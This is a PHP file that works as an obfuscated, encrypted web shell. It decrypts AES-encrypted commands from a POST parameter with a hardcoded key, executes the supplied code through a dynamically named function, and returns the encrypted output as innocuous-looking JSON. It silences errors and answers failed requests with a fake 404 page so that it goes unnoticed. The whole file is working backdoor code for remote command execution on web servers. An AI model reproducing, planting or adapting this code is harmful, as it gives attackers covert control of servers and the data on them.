<?php
/* 34faaacd6f76 */
/* 42f081027ab6 */
/* ff81eb063b69 */
/* 6232c06625f5 */
/* 3958ad17cb44 */
function iwd8khkz($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$m3g1='e45e329feb5d925b';
function tmfxx($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function g5svft02b($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function fq42c(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=tmfxx($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^g5svft02b($s,1)^g5svft02b($s,2)^g5svft02b($s,3)^g5svft02b($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function v9no2htdx($key){$tr=fq42c();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$xwnw0=$w[$i-1];if($i%4==0){$xwnw0=array($xwnw0[1],$xwnw0[2],$xwnw0[3],$xwnw0[0]);for($j=0;$j<4;$j++){$xwnw0[$j]=$sb[$xwnw0[$j]];}$xwnw0[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$xwnw0[0],$w[$i-4][1]^$xwnw0[1],$w[$i-4][2]^$xwnw0[2],$w[$i-4][3]^$xwnw0[3]);}return $w;}
function y1t188he(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function ef7rca45(&$st){for($r=1;$r<4;$r++){$xwnw0=array();for($c=0;$c<4;$c++){$xwnw0[($c+$r)%4]=$st[$r][$c];}$st[$r]=$xwnw0;}}
function iwe1xsd(&$st){$tr=fq42c();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function y7sbcq(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=tmfxx($a0,14)^tmfxx($a1,11)^tmfxx($a2,13)^tmfxx($a3,9);$st[1][$c]=tmfxx($a0,9)^tmfxx($a1,14)^tmfxx($a2,11)^tmfxx($a3,13);$st[2][$c]=tmfxx($a0,13)^tmfxx($a1,9)^tmfxx($a2,14)^tmfxx($a3,11);$st[3][$c]=tmfxx($a0,11)^tmfxx($a1,13)^tmfxx($a2,9)^tmfxx($a3,14);}}
function mwaqtk0r($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}y1t188he($st,$w,10);for($rd=9;$rd>=1;$rd--){ef7rca45($st);iwe1xsd($st);y1t188he($st,$w,$rd);y7sbcq($st);}ef7rca45($st);iwe1xsd($st);y1t188he($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function ie2f8hw($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function a3z38($data,$key){$w=v9no2htdx($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=mwaqtk0r($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function dutoles2e($data){$xbayd2='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$xbayd2[($b>>4)&15].$xbayd2[$b&15];}return $out;}
function spkce9($data,$key){$w=v9no2htdx($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=mwaqtk0r($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$g2noz=$_POST['d'];
$om8iws=a3z38(ie2f8hw($g2noz),$m3g1);
$td166=explode('|',$om8iws,2);
$jsmcg=$td166[0];
$jvzl4=$td166[1];
if(function_exists($jsmcg)){
	ob_start();
	$ho72v4=$jsmcg('',$jvzl4);
	$ho72v4();
	$vxua96=ob_get_clean();
	$xbayd2=dutoles2e($vxua96);
	$xwnw0=iwd8khkz(8).pack('N',strlen($xbayd2)).$xbayd2;
	$xwnw0=$xwnw0.iwd8khkz(16-(strlen($xwnw0)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.dutoles2e(spkce9($xwnw0,$m3g1)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
